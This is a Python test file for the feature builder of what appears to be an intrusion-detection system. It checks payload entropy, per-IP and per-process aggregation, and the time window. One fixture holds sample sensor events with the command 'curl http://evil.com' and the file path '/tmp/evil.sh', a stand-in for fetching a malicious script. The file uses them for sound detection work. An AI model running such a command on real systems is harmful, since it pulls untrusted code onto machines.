from datetime import datetime, timedelta, timezone
from services.feature_builder.builder import (
    calculate_shannon_entropy,
    compute_feature_snapshot,
)
from shared.feature_schema import FeatureSnapshot


def test_calculate_shannon_entropy():
    # Empty / None
    assert calculate_shannon_entropy(None) == 0.0
    assert calculate_shannon_entropy("") == 0.0

    # Low entropy: repeated byte "AAAA" (0x41)
    # b64 of "AAAA" is "QUFBQQ=="
    e_low = calculate_shannon_entropy("QUFBQQ==")
    assert e_low == 0.0

    # High entropy: all distinct bytes
    # "0123456789abcdef" b64 is "MDEyMzQ1Njc4OWFiY2RlZg=="
    e_high = calculate_shannon_entropy("MDEyMzQ1Njc4OWFiY2RlZg==")
    assert e_high > 3.0


def test_compute_feature_snapshot_empty():
    snapshot = compute_feature_snapshot([], window_seconds=60)
    assert isinstance(snapshot, FeatureSnapshot)
    assert len(snapshot.source_ip_features) == 0
    assert len(snapshot.process_features) == 0
    assert snapshot.window_seconds == 60


def test_compute_source_ip_features():
    t0 = datetime(2026, 8, 24, 12, 0, 0, tzinfo=timezone.utc)
    t1 = t0 + timedelta(seconds=1)
    t2 = t0 + timedelta(seconds=2)

    events = [
        {
            "event_id": "e1",
            "timestamp": t0.isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "source_ip": "192.168.1.100",
            "destination_ip": "10.0.0.1",
            "destination_port": 80,
            "packet_size_bytes": 100,
            "payload_sample_b64": "QUFBQQ==",  # Entropy 0.0
        },
        {
            "event_id": "e2",
            "timestamp": t1.isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "source_ip": "192.168.1.100",
            "destination_ip": "10.0.0.1",
            "destination_port": 443,
            "packet_size_bytes": 200,
            "payload_sample_b64": "MDEyMzQ1Njc4OWFiY2RlZg==",  # Entropy 4.0
        },
        {
            "event_id": "e3",
            "timestamp": t2.isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "source_ip": "192.168.1.100",
            "destination_ip": "10.0.0.1",
            "destination_port": 80,
            "packet_size_bytes": 300,
            "payload_sample_b64": None,
        },
    ]

    snapshot = compute_feature_snapshot(events, window_seconds=60)

    assert len(snapshot.source_ip_features) == 1
    feat = snapshot.source_ip_features[0]

    assert feat.key == "192.168.1.100"
    assert feat.request_count == 3
    assert feat.unique_ports == 2  # {80, 443}
    assert feat.average_payload_size == 200.0  # (100 + 200 + 300) / 3
    assert feat.interarrival_mean_ms == 1000.0  # deltas: 1000ms, 1000ms
    assert feat.packets_per_second == 1.5  # 3 packets / 2.0s


def test_compute_process_features():
    t0 = datetime(2026, 8, 24, 12, 0, 0, tzinfo=timezone.utc)
    t1 = t0 + timedelta(seconds=1)

    events = [
        {
            "event_id": "p1",
            "timestamp": t0.isoformat(),
            "source": "host_sensor",
            "event_type": "file_modification",
            "sensor_id": "host-1",
            "host_id": "lab-host",
            "process_name": "curl",
            "process_pid": 1234,
            "command": "curl http://evil.com",
            "file_path": "/tmp/evil.sh",
            "attributes": {"cpu_percent": 10.0},
        },
        {
            "event_id": "p2",
            "timestamp": t1.isoformat(),
            "source": "host_sensor",
            "event_type": "network_activity",
            "sensor_id": "host-1",
            "host_id": "lab-host",
            "process_name": "curl",
            "process_pid": 1234,
            "command": "curl http://evil.com",
            "attributes": {"cpu_percent": 30.0},
        },
    ]

    snapshot = compute_feature_snapshot(events, window_seconds=60)

    assert len(snapshot.process_features) == 1
    proc_feat = snapshot.process_features[0]

    assert proc_feat.key == "lab-host:1234:curl"
    assert proc_feat.file_modifications == 1
    assert proc_feat.network_connections == 1
    assert proc_feat.cpu_mean_percent == 20.0  # mean of (10.0, 30.0)
    assert proc_feat.cpu_max_percent == 30.0


def test_feature_builder_determinism():
    t0 = datetime(2026, 8, 24, 12, 0, 0, tzinfo=timezone.utc)
    events = [
        {
            "event_id": "det-1",
            "timestamp": t0.isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "host_id": "h1",
            "source_ip": "10.0.0.1",
            "destination_port": 80,
            "packet_size_bytes": 100,
        }
    ]

    s1 = compute_feature_snapshot(events)
    s2 = compute_feature_snapshot(events)

    assert s1.source_ip_features[0].request_count == s2.source_ip_features[0].request_count
    assert s1.source_ip_features[0].average_payload_size == s2.source_ip_features[0].average_payload_size


def test_feature_builder_uses_trailing_window_and_skips_invalid_events():
    t0 = datetime(2026, 8, 24, 12, 0, 0, tzinfo=timezone.utc)
    events = [
        {
            "event_id": "old",
            "timestamp": (t0 - timedelta(seconds=61)).isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "source_ip": "192.168.1.10",
            "destination_port": 22,
        },
        {
            "event_id": "current",
            "timestamp": t0.isoformat(),
            "source": "network_sensor",
            "event_type": "network_activity",
            "sensor_id": "net-1",
            "source_ip": "192.168.1.10",
            "destination_port": 80,
        },
        {"event_id": "invalid", "timestamp": "not-a-timestamp"},
    ]

    snapshot = compute_feature_snapshot(events, window_seconds=60)

    assert len(snapshot.source_ip_features) == 1
    assert snapshot.source_ip_features[0].request_count == 1
    assert snapshot.source_ip_features[0].unique_ports == 1


def test_feature_builder_has_stable_snapshot_id_and_sorted_metadata():
    timestamp = datetime(2026, 8, 24, 12, 0, tzinfo=timezone.utc).isoformat()
    events = [
        {
            "event_id": "process-1",
            "timestamp": timestamp,
            "source": "host_sensor",
            "event_type": "command_execution",
            "sensor_id": "host-1",
            "process_name": "shell",
            "process_pid": 1,
            "command": "z-command",
            "file_path": "/z",
        },
        {
            "event_id": "process-2",
            "timestamp": timestamp,
            "source": "host_sensor",
            "event_type": "file_modification",
            "sensor_id": "host-1",
            "process_name": "shell",
            "process_pid": 1,
            "command": "a-command",
            "file_path": "/a",
        },
    ]

    first = compute_feature_snapshot(events)
    second = compute_feature_snapshot(events)

    assert first.feature_id == second.feature_id
    assert first.process_features[0].metadata["file_paths"] == ["/a", "/z"]


def test_feature_builder_rejects_invalid_numeric_events():
    event = {
        "event_id": "invalid-number",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "source": "host_sensor",
        "event_type": "process_start",
        "sensor_id": "host-1",
        "process_name": "worker",
        "process_pid": 9,
        "attributes": {"cpu_percent": float("nan")},
    }

    snapshot = compute_feature_snapshot([event])

    assert len(snapshot.process_features) == 1
    assert snapshot.process_features[0].cpu_mean_percent == 0.0
    assert snapshot.process_features[0].cpu_max_percent == 0.0
    assert snapshot.process_features[0].metadata["cpu_min_percent"] == 0.0
